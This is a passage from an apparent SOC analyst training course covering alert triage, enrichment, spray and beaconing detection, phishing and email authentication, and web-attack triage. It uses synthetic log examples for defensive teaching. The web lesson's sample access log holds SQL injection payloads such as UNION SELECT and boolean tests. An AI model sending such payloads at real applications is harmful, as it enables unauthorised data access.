  reputation. Action: contain per runbook, escalate.

BENIGN TRUE POSITIVE: the detection fired, the activity happened,
  but it is legitimate (admin script, approved pen test, scanner).
  Evidence: change ticket / owner confirmation / allow-list match.
  Action: close with reason; feed the tuning backlog.

FALSE POSITIVE: the detection fired on activity that did not
  happen as interpreted (parse error, logic bug, clock skew).
  Evidence: the misparse or logic gap itself.
  Action: close with reason; detection-engineering ticket —
  the FP is a gift: it is free tuning data.

MALICIOUS-LOOKING BUT INCONCLUSIVE: cannot reach any of the above
  with available evidence. Action: gather the named missing
  evidence OR escalate with the gap stated. NEVER guess.`,
        fields: [
          { name: 'evidence stack', meaning: 'behavior + context + reputation — one alone is not a verdict' },
          { name: 'owner confirmation', meaning: 'the human who owns the system is authoritative context, properly logged' },
          { name: 'the FP-as-gift framing', meaning: 'false positives are tuning data — closing them well improves the whole SOC' },
        ],
        proves: 'That classification is an evidence-backed decision, not a vibe with a dropdown',
        doesNotProve: 'That the taxonomy covers everything — inconclusive is a legitimate, honest state',
        correlateWith: ['change management system', 'asset owners in the CMDB', 'the detection-tuning backlog'],
      },
    ],
    interview: [
      'Walk me through your triage loop step by step. Which step do juniors skip, and what does skipping it cost?',
      'What is a benign true positive? Give an example and its closure evidence.',
      'When is "inconclusive, pending evidence" the right classification — and why is guessing worse?',
    ],
    refs: [
      { label: 'NIST SP 800-61 — incident handling: triage and incident declaration guidance', note: 'the lifecycle frame your loop implements' },
      { label: 'CIS Controls v8 — Control 17 (Incident Response Management)', note: 'what "good" process looks like from an audit perspective' },
    ],
    summary: {
      keyPoints: [
        'The loop: read detection → enrich → correlate → classify → decide → document — every alert, every time.',
        'Three dispositions plus honest-inconclusive: TP (malicious), benign-TP, FP — each with different closure evidence.',
        'Classification without action is commentary; contain per runbook and escalate with context.',
        'The "not yet established" section is the L2 gift: scope boundaries stated, not implied.',
      ],
      next: 'The next lesson gives the loop its fuel: the enrichment toolkit — the lookups, in what order, and what each can and cannot tell you.',
    },
  },

  'l1-10': {
    intro: 'Enrichment is the difference between an alert and an investigation: every lookup you perform either narrows or widens the space of plausible explanations. The on-shift problem: know the toolkit — asset inventories, identity stores, reputation services, threat feeds — and know the failure modes of each source, because an enrichment that overstates its confidence is worse than none. This lesson covers the standard lookups, in the standard order, with honest interpretations.',
    prereqs: ['l1-09'],
    baseline: [
      { context: 'Asset enrichment (CMDB)', normal: 'Owner, role, criticality, OS found; contact established when needed', suspicious: 'Missing or stale records, orphaned assets with no owner', note: 'A wrong CMDB answer is worse than none — sanity-check role against observed telemetry (a "print server" running SQL is a finding)' },
      { context: 'IP/domain reputation', normal: 'Consistent verdicts across vendors: known-bad, known-good CDN, no-data', suspicious: 'Single-vendor "malicious" verdicts with no supporting detail, or recently-registered domains with corporate-sounding names', note: 'Reputation is a prior, not a verdict — read WHY a source says malicious (associated campaign? single report? hygiene?)' },
      { context: 'File hash lookups', normal: 'Known software with vendor signatures and prevalence; or no-data for custom binaries', suspicious: 'Low-prevalence unsigned binaries with generic names, or hashes seen only in malware reports', note: 'No-data on a hash is expected for in-house tools; reputation tells you about the FILE, never the host or user' },
    ],
    evidence: [
      {
        label: 'The enrichment ladder applied to one alert', source: 'Multiple enrichment systems (synthetic training data)',
        kind: 'other',
        content: `ALERT: outbound connection to 198.51.100.7 from corp-wks-0142 (09:14)

STEP 1 — ASSET (who is talking?)
  CMDB: corp-wks-0142 | owner: m.chen (finance) |
  role: standard workstation | criticality: medium | OS: Win 11
STEP 2 — IDENTITY (who was logged in?)
  SIEM auth: CORP\\m.chen interactive since 08:52
STEP 3 — DESTINATION (where did it go?)
  Passive DNS: 198.51.100.7 -> update-check-example.net (first
  seen 3 days ago), 40 other domains historically on this IP
  (shared hosting = weak attribution)
STEP 4 — PROCESS (what made the call?)
  Sysmon 3: Image=C:\\Users\\m.chen\\AppData\\Local\\Temp\\update.exe
STEP 5 — FILE (what is that binary?)
  Hash lookup: no vendor detections, 2/70 engines, first seen
  never — low prevalence, unsigned, no company metadata

ASSESSMENT INPUT: young domain + Temp execution + unsigned low-
prevalence binary + finance user. Each weak alone; together they
justify escalation. Note what is MISSING: sandbox detonation,
capture of the payload, business context for update-check domain.`,
        fields: [
          { name: 'STEP 1-2 (asset, identity)', meaning: 'internal context first: the cheapest, most reliable lookups you own' },
          { name: 'STEP 3 (passive DNS)', meaning: 'domain/IP history — age and sharing patterns, with attribution honestly weak on shared hosting' },
          { name: 'STEP 4-5 (process, file)', meaning: 'endpoint truth: which binary, and its reputation profile' },
          { name: 'ASSESSMENT INPUT', meaning: 'enrichment output = weighted evidence, never a verdict by itself' },
        ],
        proves: 'The standard enrichment order (asset → identity → destination → process → file) and how evidence compounds',
        doesNotProve: 'Malice — the final line names what is still missing, which is exactly what the escalation requests',
        correlateWith: ['sandbox detonation of the binary (next step)', 'the mail gateway for delivery vector'],
      },
      {
        label: 'Reputation result, read critically', source: 'Threat intelligence lookup (synthetic training data)',
        kind: 'other',
        content: `LOOKUP: 198.51.100.7 (synthetic training example)

Vendor A: malicious - "associated with spam infrastructure" (2024)
Vendor B: no detections, category: "shared hosting"
Vendor C: suspicious - hygiene score 6/100 (ports open, no reverse
          DNS, listed once on a minor blocklist 11 months ago)

READING:
- Verdicts DISAGREE: one historic spam association, one neutral,
  one hygiene penalty. Nothing names active malware C2.
- "Shared hosting" weakens any single-domain attribution.
- Hygiene scores penalize misconfiguration — not attack evidence.

HONEST LINE FOR THE TICKET: "mixed reputation; historic spam
association, no current malware association; treat as weak
indicator requiring endpoint-side corroboration, not as a verdict."`,
        fields: [
          { name: 'disagreeing vendors', meaning: 'normal — read the WHY behind each verdict, not the color of the badge' },
          { name: 'hygiene score', meaning: 'measures configuration quality, which correlates with abuse potential but proves nothing' },
          { name: 'HONEST LINE', meaning: 'the ticket-ready summary that keeps enrichment honest about its own limits' },
        ],
        proves: 'How a professional reads enrichment: source-by-source reasoning with confidence stated',
        doesNotProve: 'Anything about the connection in question — reputation describes history, not this event',
        correlateWith: ['the endpoint evidence from the first artifact', 'multiple reputation vendors before writing the summary'],
      },
    ],
    interview: [
      'Give me your enrichment order for an endpoint alert, and defend why internal lookups come first.',
      'Two reputation vendors disagree about an IP. What do you write in the ticket?',
      'What can a file-hash lookup never tell you, no matter how many engines answer?',
    ],
    refs: [
      { label: 'FIRST CVSS and intelligence-sharing practices — indicator confidence conventions (FIRST services)', note: 'the community standards for stating confidence in shared indicators' },
      { label: 'CIS Controls v8 — Control 1/2 (asset and software inventory) as enrichment sources', note: 'why inventory quality determines enrichment quality' },
    ],
    summary: {
      keyPoints: [
        'Enrich in order: asset → identity → destination → process → file; internal truth before external opinion.',
        'Reputation results are read critically: why the verdict, from when, with what confidence — vendors disagree honestly.',
        'Hash lookups describe files, never hosts or users; no-data is expected for in-house software.',
        'Enrichment output is weighted evidence with named gaps — not a verdict.',
      ],
      next: 'Next, the attack catalog you will meet on shift: the weekly attacks of an L1 queue, attack by attack, with their evidence signatures.',
    },
  },

  'l1-11': {
    intro: 'This lesson is the catalog of your working week: phishing, credential stuffing, password spraying, malware droppers, suspicious sign-ins, beaconing, the lot — each with the alert shape it produces and the quick assessment path. The on-shift problem is pattern recognition with discipline: you have seen this attack family before, you know its typical evidence, and you know which two or three checks separate the real cases from the noise. Learn the signatures here so your brain is free for the genuinely odd cases.',
    prereqs: ['l1-09', 'l1-10'],
    baseline: [
      { context: 'Credential attacks (spray/stuffing)', normal: 'Login failures clustered by bad typing, stale service credentials, expired passwords', suspicious: 'Failures across many accounts from one source (spray), or one account hammered from many sources (stuffing, credential lists)', note: 'The pivot question: did ANY success appear in the failure pattern? That single query decides the case' },
      { context: 'Beaconing-like network behavior', normal: 'Update checkers, monitoring agents, chat clients — regular intervals by design', suspicious: 'Regular intervals + jitter + raw-IP destinations + no DNS history, especially from Temp-path processes', note: 'Regularity alone is meaningless (everything beacons); it is regularity + destination reputation + process provenance together' },
      { context: 'Suspicious sign-ins', normal: 'New device + same geography + plausible client (VPN exit reuse, new laptop)', suspicious: 'New country + unfamiliar ASN + legacy auth protocols + immediate mailbox rule creation', note: 'Stack the signals: any single one is survivable; the stack plus post-logon behavior is the case' },
    ],
    evidence: [
      {
        label: 'Password spray — the failure pattern and the one success that matters', source: 'Identity logs in SIEM (synthetic training data)',
        kind: 'query',
        content: `# The spray, as the analyst first sees it:
index=auth EventCode=4625 earliest=-1h
| stats count by TargetUserName, IpAddress
| sort -count

TargetUserName   IpAddress        count
jsmith           203.0.113.88     1
rkumar           203.0.113.88     1
amara.okoye      203.0.113.88     1
mbilge           203.0.113.88     1
(167 more users, each count = 1, all from 203.0.113.88)

# THE pivot query — did anything succeed?
index=auth (EventCode=4624 OR EventCode=4768) IpAddress=203.0.113.88
  -> 4624: CORP\\svc_helpdesk  09:41:57Z  LogonType: 3
  -> spray hit ONE account. The case is now about svc_helpdesk.`,
        fields: [
          { name: 'one failure per user', meaning: 'breadth-over-depth: the spray signature — one attempt each defeats lockout policies' },
          { name: 'single IpAddress across all rows', meaning: 'one coordinated source — the grouping that names the attack' },
          { name: 'the success query', meaning: 'the only question that matters: what did the spray WIN?' },
          { name: 'svc_helpdesk success', meaning: 'a service account hit — now check what it accessed in the next hours' },
        ],
        proves: 'The complete spray pattern: breadth-failures from one source, and the account that fell',
        doesNotProve: 'That svc_helpdesk\'s credentials are being used maliciously — check its baseline activity next (normal vs post-09:41 behavior)',
        correlateWith: ['svc_helpdesk activity timeline post-09:41', 'any new logon sessions for that account', 'firewall logs for the spray source'],
      },
      {
        label: 'Beaconing — regular, jittered, from the wrong process', source: 'Flow telemetry + endpoint (synthetic training data)',
        kind: 'netflow',
        content: `# Connections from corp-wks-0142 to 203.0.113.99:443, 12 hours:

09:14:35  09:26:41  09:38:47  09:50:52  10:02:58  10:15:04
10:27:09  10:39:15  10:51:20  11:03:26  11:15:31  11:27:37 ...

# Intervals: 12m06s, 12m06s, 12m05s, 12m06s, 12m06s, 12m05s ...
# -> regular ~12-minute cycle with ~1s jitter. Machine-timed.

# Endpoint side (the decider):
Sysmon 3 events, all ProcessGuid = {a1b2c3d4-...} = Temp\\update.exe
# A legitimate updater exists? Compare: vendor updaters run from
# Program Files, signed, with DNS names -- this has NONE of those.`,
        fields: [
          { name: 'interval regularity + jitter', meaning: 'sleep-based C2 timers produce exactly this fingerprint — but so do update checkers' },
          { name: 'ProcessGuid = Temp\\update.exe', meaning: 'the decider: provenance. Legitimate updaters do not live in Temp' },
          { name: 'destination = raw IP', meaning: 'no DNS name in the connection record — reduces attribution but also matches C2 tradecraft avoiding logs' },
        ],
        proves: 'Machine-timed regular contact from an untrusted binary — the strongest single beaconing case an L1 can build',
        doesNotProve: 'Data exfiltration — beaconing proves a channel; content volume (orig_bytes) and endpoint evidence prove movement',
        correlateWith: ['bytes per connection (small = check-in; large = exfil-shaped)', 'the binary\'s other behavior (Sysmon 11 file writes)', 'sandbox detonation'],
      },
    ],
    interview: [
      'Spray vs stuffing vs brute force: define each by its failure pattern, then tell me the single query that decides all three cases.',
      'Beaconing alerts: what legitimate enterprise behavior mimics them, and what separates the real ones?',
      'Walk me through the aftermath of finding one successful logon inside a spray campaign.',
    ],
    refs: [
      { label: 'MITRE ATT&CK — Credential Access: Password Spraying (T1110.003), Brute Force (T1110)', note: 'the technique pages with real detection guidance' },
      { label: 'MITRE ATT&CK — Command and Control: Application Layer Protocol and automated exfiltration patterns', note: 'frames C2 beaconing behavior for detection thinking' },
    ],
    summary: {
      keyPoints: [
        'Spray = one failure each across many users from one source; stuffing = one user from many sources; the success-pivot query decides both.',
        'Beaconing = regularity + jitter + destination reputation + process provenance — never regularity alone.',
        'Suspicious sign-ins are signal stacks: geography + ASN + protocol + post-logon behavior.',
        'Each attack family has a two-to-three-check quick path; learn them so attention goes to the genuinely odd.',
      ],
      next: 'The first deep attack family: email — analysis fundamentals next, authentication evidence (SPF/DKIM/DMARC) right after.',
    },
  },

  'l1-12': {
    intro: 'Phishing remains the number one way organizations get breached, which makes email the evidence source you will read most often. The on-shift problem: open a reported email and decide — fast and defensibly — whether it is a credential harvest, malware delivery, BEC pretext or legitimate mail that frightened a user. This lesson teaches the anatomy of an email and the triage path: headers first, then links and attachments, then verdict and scope (who else got it?).',
    prereqs: ['l1-09'],
    baseline: [
      { context: 'Reported "phishing" by users', normal: 'Marketing mail, newsletters the user forgot subscribing to, internal automated notifications', suspicious: 'Urgency + credential pages + lookalike domains, or attachments from first-time senders with business pretexts', note: 'User reports are a sensor — noisy but zero-miss on the truly targeted lures; thank reporters even on benigns' },
      { context: 'Links in mail', normal: 'Marketing redirect chains, URL shorteners from real marketing platforms', suspicious: 'Lookalike domains of your SSO portal, open redirects on legitimate sites, login pages with no SSO', note: 'Reputation of the final destination, plus the login-page-vs-corporate-SSO test, settles most link cases' },
      { context: 'Attachments', normal: 'Documents from known partners, internal files, calendar invites', suspicious: 'Office docs with macros from unknown senders, ISO/img containers, password-protected archives "for security"', note: 'Sandbox detonation beats static fear — and the mail gateway\'s verdict is context, not proof' },
    ],
    evidence: [
      {
        label: 'Email headers — the triage starting block', source: 'Mail gateway / reported message (synthetic training data)',
        kind: 'email',
        content: `Received: from mail-out.example-marketing.net (203.0.113.20)
  by mx.corp.example with SMTP id 8f2a1; Fri, 14 Mar 2026 09:02:11 +0000
Authentication-Results: mx.corp.example;
  spf=pass (sender IP is authorized) smtp.mailfrom=example-marketing.net;
  dkim=pass (2048-bit key) header.d=example-marketing.net;
  dmarc=pass (p=none) header.from=example-marketing.net
From: "Payroll Services" <payroll@example-marketing.net>
Reply-To: payroll.team@mail-lookalike-example.com
Subject: ACTION REQUIRED: payroll verification
To: m.chen@corp.example
Date: Fri, 14 Mar 2026 09:02:05 +0000
Content-Type: text/html

# Body: corporate-styled payroll notice; link labeled "Verify your
# payroll details" -> hxxps://mail-lookalike-example[.]com/verify`,
        fields: [
          { name: 'Authentication-Results', meaning: 'SPF/DKIM/DMARC verdicts — PASSING here proves the mail genuinely came from that domain, NOT that the domain is trustworthy (attackers configure their own domains properly)' },
          { name: 'From vs Reply-To', meaning: 'display sender vs where replies go — a mismatched Reply-To to a different domain is a classic BEC tell' },
          { name: 'lookalike domain', meaning: 'the actual malicious infrastructure — registered to look like something you trust' },
          { name: 'link labeled vs link target', meaning: 'anchor text is costume; the href is the truth' },
        ],
        proves: 'Delivery path and sender authenticity facts — plus the mismatch between what the user saw and where interaction would go',
        doesNotProve: 'That recipients interacted — that needs mail gateway click logs and web proxy logs',
        correlateWith: ['how many recipients received the same mail (gateway search)', 'proxy logs for anyone visiting the lookalike domain', 'DNS/WHOIS age of the lookalike domain'],
      },
      {
        label: 'Scope query — who else received the campaign', source: 'Mail gateway search (synthetic training data)',
        kind: 'query',
        content: `# Same sender or same link across the estate, last 24h:
mail_gateway search: sender_domain="mail-lookalike-example.com"
  OR link Contains "mail-lookalike-example.com"
  time range: last 24h

RESULTS:
  4 messages total, 4 recipients:
  09:02  m.chen@corp.example      (clicked: no  — proxy shows no visit)
  09:03  j.abiodun@corp.example   (clicked: YES — 09:11 proxy hit,
                                   credential page, 09:12 SSO failure
                                   then success from her host)
  09:03  r.varga@corp.example     (clicked: no)
  09:05  t.nakamura@corp.example  (clicked: no)

CASE: 1 of 4 clicked; 1 credential entry strongly suspected ->
escalate with j.abiodun as the primary focus: reset credentials,
revoke sessions, check her sign-ins post-09:12.`,
        fields: [
          { name: '4 messages, 4 recipients', meaning: 'the campaign scope — small and targeted-looking, not a mass blast' },
          { name: 'clicked: YES (j.abiodun)', meaning: 'proxy + gateway correlation: the user who changes the case from phishing to potential compromise' },
          { name: 'SSO failure then success', meaning: 'the credential-entry signature visible on the identity side — corroborates without asking the user first' },
        ],
        proves: 'Full scoping: recipients, interaction, and the one account needing immediate action',
        doesNotProve: 'What the attacker did with the submitted credential — that is the escalation\'s first investigation step',
        correlateWith: ['j.abiodun\'s sign-in history', 'SSO/IdP logs for the account', 'the lookalike domain\'s infrastructure'],
      },
    ],
    interview: [
      'SPF passes on a phishing email. Explain how that happens and what it teaches about authentication results.',
      'Walk me through first actions on a user-reported phishing email.',
      'How do you scope a phishing campaign — name the systems you query and the correlation that finds victims.',
    ],
    refs: [
      { label: 'RFC 5321/5322 — SMTP and Internet Message Format', note: 'what headers actually are, from the protocol source' },
      { label: 'CISA guidance on phishing reporting and handling', note: 'public-sector best practice for response actions' },
    ],
    summary: {
      keyPoints: [
        'Headers first: authentication results, Received chain, From vs Reply-To mismatches.',
        'Passing SPF/DKIM/DMARC proves sender authenticity of THAT domain — attackers run well-configured domains too.',
        'Anchor text is costume; the href and its final destination are the truth.',
        'Scoping = gateway search (recipients) + proxy correlation (who clicked) + identity correlation (who submitted).',
      ],
      next: 'The next lesson goes deep on the authentication trio — SPF, DKIM, DMARC — as evidence you will read on every email case.',
    },
  },

  'l1-20': {
    intro: 'Email authentication is the most commonly misread evidence in phishing triage: analysts quote "SPF passed" as if it meant safe, and "DMARC failed" as if it meant caught. The on-shift problem: read the three mechanisms precisely — what each verifies, against which identity, and what its failure or pass actually licenses you to conclude. This lesson makes SPF, DKIM and DMARC rigorous, then shows how attackers arrange for all three to pass.',
    prereqs: ['l1-12'],
    baseline: [
      { context: 'SPF results', normal: 'pass for legitimate senders INCLUDING bulk marketing platforms authorized via SPF includes', suspicious: 'softfail/fail from domains that should be authenticated — but also: pass from attacker-controlled domains that listed their own servers', note: 'SPF answers "was the sending IP authorized by the envelope domain\'s owner" — nothing about the From: the user saw, nothing about trustworthiness' },
      { context: 'DKIM results', normal: 'pass with a valid signature from the claiming domain', suspicious: 'missing signature on domains that always sign; and passes on attacker domains (they sign their own mail)', note: 'DKIM proves integrity and d= domain authenticity — the signature is only as trustworthy as the domain that made it' },
      { context: 'DMARC results', normal: 'pass (aligned) for your own domain\'s legitimate mail, reject/quarantine enforced for your domain', suspicious: 'DMARC pass with a LOOKALIKE d= (alignment to the lookalike, not to you); or p=none on your own domain letting spoofed mail through', note: 'DMARC alignment is the key concept: it BINDS From: to SPF/DKIM identities — read which domain actually aligned' },
    ],
    evidence: [
      {
        label: 'Three headers, three different stories', source: 'Mail gateway authentication results (synthetic training data)',
        kind: 'email',
        content: `--- MAIL 1: genuine partner mail ---
Authentication-Results:
  spf=pass smtp.mailfrom=partner.example.com;
  dkim=pass header.d=partner.example.com;
  dmarc=pass (p=reject) header.from=partner.example.com
From: billing@partner.example.com
# All aligned to partner.example.com. Trustworthy AUTHENTICATION.
# (Whether the CONTENT is a scam is a separate question.)

--- MAIL 2: spoof attempt against YOUR domain ---
Authentication-Results:
  spf=fail smtp.mailfrom=corp.example.com (IP not authorized);
  dkim=none; dmarc=fail (p=reject) header.from=corp.example.com
From: "IT Security" <it-security@corp.example.com>
# Classic spoof: claims your domain, fails everything. With p=reject
# enforced this was quarantined BEFORE user impact. The quarantine
# IS the control working; the alert is the audit trail.

--- MAIL 3: attacker's own well-configured domain ---
Authentication-Results:
  spf=pass smtp.mailfrom=corp-secure-example.net;
  dkim=pass header.d=corp-secure-example.net;
  dmarc=pass (p=none) header.from=corp-secure-example.net
From: "IT Security" <it-security@corp-secure-example.net>
# Everything PASSES — because the attacker configured their
# lookalike domain properly. Authentication is perfect;
# the deception is in the NAME, not the headers.`,
        fields: [
          { name: 'alignment (header.from vs mailfrom vs header.d)', meaning: 'DMARC\'s core: which domain do SPF/DKIM actually vouch for, and does it match the From: the user saw' },
          { name: 'p=reject / p=none', meaning: 'the domain owner\'s policy: enforce or monitor — p=none means spoofed mail still delivers' },
          { name: 'MAIL 3 pattern', meaning: 'the exam-grade lesson: full passes on a lookalike — authentication proves identity, not intent' },
        ],
        proves: 'How to read the trio precisely: SPF (IP ↔ envelope domain), DKIM (signature ↔ d= domain), DMARC (alignment ↔ From:)',
        doesNotProve: 'Safety in any of the three cases — content and intent are separate assessments from authentication',
        correlateWith: ['WHOIS/RDAP age of unfamiliar domains', 'the user-visible From: display name (costume layer)', 'gateway click/interaction logs'],
      },
      {
        label: 'Your own domain\'s DMARC policy — the defensive half', source: 'DNS records (synthetic training data)',
        kind: 'dns',
        content: `# corp.example DNS (synthetic):
corp.example.        TXT "v=spf1 include:_spf.corp.example
                       include:mailgun.org -all"
_dmarc.corp.example. TXT "v=DMARC1; p=reject;
                       rua=mailto:dmarc-reports@corp.example;
                       pct=100"

READING:
- spf -all: only listed senders may use the envelope; hard fail.
- p=reject, pct=100: 100% of failing mail is refused — the strong
  policy that stopped MAIL 2 above.
- rua=mailto: aggregate reports arrive daily — your evidence that
  spoofing attempts ARE happening, plus what the world tried to
  send as you.`,
        fields: [
          { name: 'v=spf1 ... -all', meaning: 'the authorized-sender list; -all is a hard fail, ~all a soft one' },
          { name: 'p=reject', meaning: 'the enforcement teeth: failing mail is refused rather than delivered' },
          { name: 'rua=mailto:', meaning: 'aggregate reporting — a free sensor on who is trying to spoof your domain' },
        ],
        proves: 'That email authentication is a two-sided control: your policy protects your users FROM spoofed you; reports evidence the attempts',
        doesNotProve: 'Protection against lookalike domains (MAIL 3) — that is a domain-monitoring and user-training problem, not DMARC\'s job',
        correlateWith: ['DMARC aggregate reports (the spoofing sensor)', 'domain-lookalike monitoring feeds'],
      },
    ],
    interview: [
      'Explain DMARC alignment in one sentence, then explain why all-three-pass can still be phishing.',
      'What does p=none on your own domain mean operationally, and what is the maturity path?',
      'SPF fail vs softfail vs temperror: what happened technically in each case?',
    ],
    refs: [
      { label: 'RFC 7208 — Sender Policy Framework (SPF, 2014)', note: 'the exact evaluation semantics' },
      { label: 'RFC 6376 — DomainKeys Identified Mail (DKIM) Signatures (2011)', note: 'what a signature actually covers' },
      { label: 'RFC 7489 — Domain-based Message Authentication, Reporting and Conformance (DMARC, 2015)', note: 'alignment and policy semantics from the source' },
    ],
    summary: {
      keyPoints: [
        'SPF: sending IP vs envelope domain. DKIM: signature vs d= domain. DMARC: alignment of those with From:.',
        'Passing authentication proves domain authenticity, never intent — attackers configure their domains properly.',
        'p=reject/pct=100 is the enforcement posture; rua reports are a free spoofing sensor.',
        'Lookalike domains are outside DMARC\'s reach — different control, different lesson.',
      ],
      next: 'From email to web: the next lesson covers the OWASP attack essentials an L1 sees in web and proxy alerts.',
    },
  },

  'l1-21': {
    intro: 'Web attacks fill proxy and WAF alerts — SQLi attempts, XSS, path traversal, file-upload abuse — and L1s waste hours treating automated scanner noise as targeted attacks. The on-shift problem: read a web alert and separate the three realities: background internet scanning (constant, untargeted), exploitable-but-unexploited weaknesses, and actual successful exploitation. This lesson covers the OWASP essentials through that triage lens.',
    prereqs: ['l1-03', 'l1-09'],
    baseline: [
      { context: 'Internet-facing web logs', normal: 'Constant scanner noise: probes for /wp-admin, .env files, known-CVE paths — the weather of the public internet', suspicious: 'Probes that match YOUR application\'s actual framework and version, or successful responses (200 with data) following error responses', note: 'The pattern to watch is the TRANSITION: repeated 4xx errors suddenly becoming 2xx — that is the exploitation signature' },
      { context: 'WAF alerts', normal: 'Blocked (403) SQLi/XSS payloads from scanners — the control working as designed', suspicious: 'WAF bypass patterns (encoding tricks), alerts followed by unusual application behavior (new admin users, unexpected file uploads)', note: 'Blocked = contained; the alert is audit trail. What matters is what was NOT blocked' },
      { context: 'File uploads', normal: 'Expected document types through validated upload flows, AV-scanned', suspicious: 'Executable content uploaded with image extensions, uploads followed by that file being requested as a script', note: 'The two-step signature — upload then execute — is the pattern; neither alone is conclusive' },
    ],
    evidence: [
      {
        label: 'Web server access log — noise to signal', source: 'Web application access log (synthetic training data)',
        kind: 'proxy',
        content: `# Background noise (the internet weather — all 404/403):
03:12:01 203.0.113.10 "GET /wp-login.php" 404
03:12:03 203.0.113.10 "GET /.env" 404
03:14:44 203.0.113.30 "GET /admin/config.php" 403
04:01:09 203.0.113.55 "GET /vendor/phpunit/eval-stdin.php" 404

# The pattern that changes the case (targeted + transitions):
09:44:12 203.0.113.99 "GET /api/v1/items?id=1" 200
09:44:19 203.0.113.99 "GET /api/v1/items?id=1'" 500
09:44:25 203.0.113.99 "GET /api/v1/items?id=1' AND 1=1--" 200
09:44:31 203.0.113.99 "GET /api/v1/items?id=1' AND 1=2--" 200
09:45:02 203.0.113.99 "GET /api/v1/items?id=1' UNION SELECT null,user()--" 200
# Error -> different responses for TRUE/FALSE conditions -> data
# returned. That is SQL injection WORKING, not being attempted.`,
        fields: [
          { name: '404/403 blocks (top)', meaning: 'scanner weather: untargeted probes for common software — baseline, not incident' },
          { name: "1=1 vs 1=2 response difference", meaning: 'the boolean-difference test: the application is answering the injected question — the proof of SQLi' },
          { name: 'UNION SELECT ... 200', meaning: 'data exfiltration-shaped query succeeding — escalation territory' },
          { name: 'single source, methodical timing', meaning: 'one operator working a methodology, seconds apart — human/tool rhythm, not spray' },
        ],
        proves: 'The distinction between attempted (noise) and successful (the 500→200 transition with boolean control) web exploitation',
        doesNotProve: 'What data left — that needs the application\'s own logs, database audit, and the queries the attacker actually ran',
        correlateWith: ['database audit logs for the same window', 'application logs (what did those queries return?)', 'the source IP\'s other activity'],
      },
      {
        label: 'WAF event — blocked, and what that means', source: 'Web Application Firewall (synthetic training data)',
        kind: 'firewall',
        content: `WAF EVENT 2026-03-14T09:46:10Z
rule_id: 942100-11  (SQL Injection Attack Detected via libinjection)
action: BLOCKED (403 returned)
client: 203.0.113.99
request: GET /api/v1/items?id=1%27%20OR%201%3D1--
app: storefront-api (prod)

CONTEXT: same source as the access-log case above. The attacker
tried the OR-1=1 form AFTER the UNION form succeeded — blocked
here, but the WAF only covers the storefront path. The internal
reporting endpoint (/api/internal/*) has NO WAF coverage:
coverage gap now part of the escalation.`,
        fields: [
          { name: 'action: BLOCKED', meaning: 'this request never reached the application — the control held for THIS path' },
          { name: 'rule_id + libinjection', meaning: 'the detection method — useful when judging bypass risk' },
          { name: 'coverage gap note', meaning: 'the operational insight: WAF protects paths, and attackers find the uncovered ones — gaps belong in the escalation' },
        ],
        proves: 'That the specific payload was blocked on the protected path, and where protection ends',
        doesNotProve: 'That the overall attack failed — the earlier successful UNION queries show it did not',
        correlateWith: ['the access log from the first artifact', 'internal API logs (uncovered path)', 'database-side audit'],
      },
    ],
    interview: [
      'How do you tell scanner noise from targeted web attacks in an access log? Give the exact transition pattern.',
      'A WAF blocked an SQLi payload. What does that prove, and what does it NOT prove?',
      'Why does upload-then-request matter more than either event alone?',
    ],
    refs: [
      { label: 'OWASP Top 10 (2025 release) — the reference categorization of web application risks', note: 'the shared vocabulary for web findings' },
      { label: 'OWASP ModSecurity Core Rule Set documentation', note: 'what WAF rules actually detect, and their limits' },
    ],
    summary: {
      keyPoints: [
        'Public web assets receive constant scanner noise — that is weather, not incidents.',
        'The exploitation signature is the transition: repeated errors suddenly succeeding, boolean-different responses.',
        'WAF BLOCKED means that path held; coverage gaps (unprotected endpoints) belong in escalations.',
        'Upload-then-execute is the two-step pattern for file-upload abuse.',
      ],
      next: 'Next: incident response fundamentals — NIST 800-61 — so your escalations land inside a real response lifecycle.',
    },
  },

  'l1-13': {
    intro: 'Everything you do on shift lives inside an incident response lifecycle, and analysts who know the lifecycle write better tickets, make better containment calls and survive major incidents. The on-shift problem: know which phase you are in, what your role is in it, and what the next phase needs from you NOW (evidence preservation during containment, documentation during analysis). This lesson teaches the NIST 800-61 lifecycle as an operating manual, not a poster.',
    prereqs: ['l1-09'],
    baseline: [
      { context: 'Preparation-phase signals', normal: 'Runbooks exist and match reality; contact lists current; playbooks rehearsed', suspicious: 'The runbook you need does not exist, or refers to systems that were decommissioned — every such discovery is a preparation finding to file', note: 'Preparation gaps found mid-incident get documented and fixed after; noticing them IS part of the job' },
      { context: 'Containment urgency', normal: 'Containment decisions balance evidence preservation against spreading damage, per runbook authority', suspicious: 'Rebuilding/re-imaging before evidence capture; or refusing containment while "investigating more" as damage spreads', note: 'The classic tension: capture volatile evidence (memory) BEFORE isolation where feasible — know your runbook\'s order of operations' },
      { context: 'Communication during incidents', normal: 'Regular updates to the incident lead at defined intervals; stakeholders informed per template', suspicious: 'Silence for hours, or uncoordinated direct-to-business updates from multiple analysts', note: 'During majors, communication is a deliverable with the same weight as analysis' },
    ],
    evidence: [
      {
        label: 'The lifecycle mapped to your actual actions', source: 'Training reference (synthetic training data)',
        kind: 'other',
        content: `NIST SP 800-61 phase      what YOU actually do
---------------------    ----------------------------------------
PREPARATION              maintain runbooks, know contacts,
                         keep tooling working, train
DETECTION & ANALYSIS     triage alerts (your whole L1 loop),
                         declare incident with initial scope,
                         start the evidence trail
CONTAINMENT              isolate hosts, disable accounts,
                         block indicators - per runbook;
                         PRESERVE evidence while containing
ERADICATION              (mostly L2) remove persistence,
                         you provide the evidence trail
RECOVERY                 (L2 + system owners) restore,
                         you watch for re-compromise signals
POST-INCIDENT            your ticket becomes the record that
                         feeds lessons learned — write it so
                         the AAR can use it

INCIDENT DECLARATION is the hinge: severity + scope + business
impact stated together, with the evidence that supports each.`,
        fields: [
          { name: 'DETECTION & ANALYSIS row', meaning: 'your home phase — and where declaration happens' },
          { name: 'CONTAINMENT + PRESERVE', meaning: 'the tension to manage: contain the spread, keep the evidence alive' },
          { name: 'POST-INCIDENT row', meaning: 'tickets are future training data — written for readers you will never meet' },
        ],
        proves: 'A concrete mapping from the lifecycle poster to daily actions',
        doesNotProve: 'That phases are sequential in practice — real incidents loop back constantly; the model is a checklist, not a clock',
        correlateWith: ['your runbook library', 'the incident-command structure for majors'],
      },
      {
        label: 'Evidence preservation during containment — the order of operations', source: 'Runbook excerpt (synthetic training data)',
        kind: 'other',
        content: `RUNBOOK: Endpoint compromise - containment sequence

1. CAPTURE VOLATILE FIRST (before isolation if time allows):
   - memory image (per approved tooling) — 10 min typical
   - running-process/network snapshot via EDR timeline export
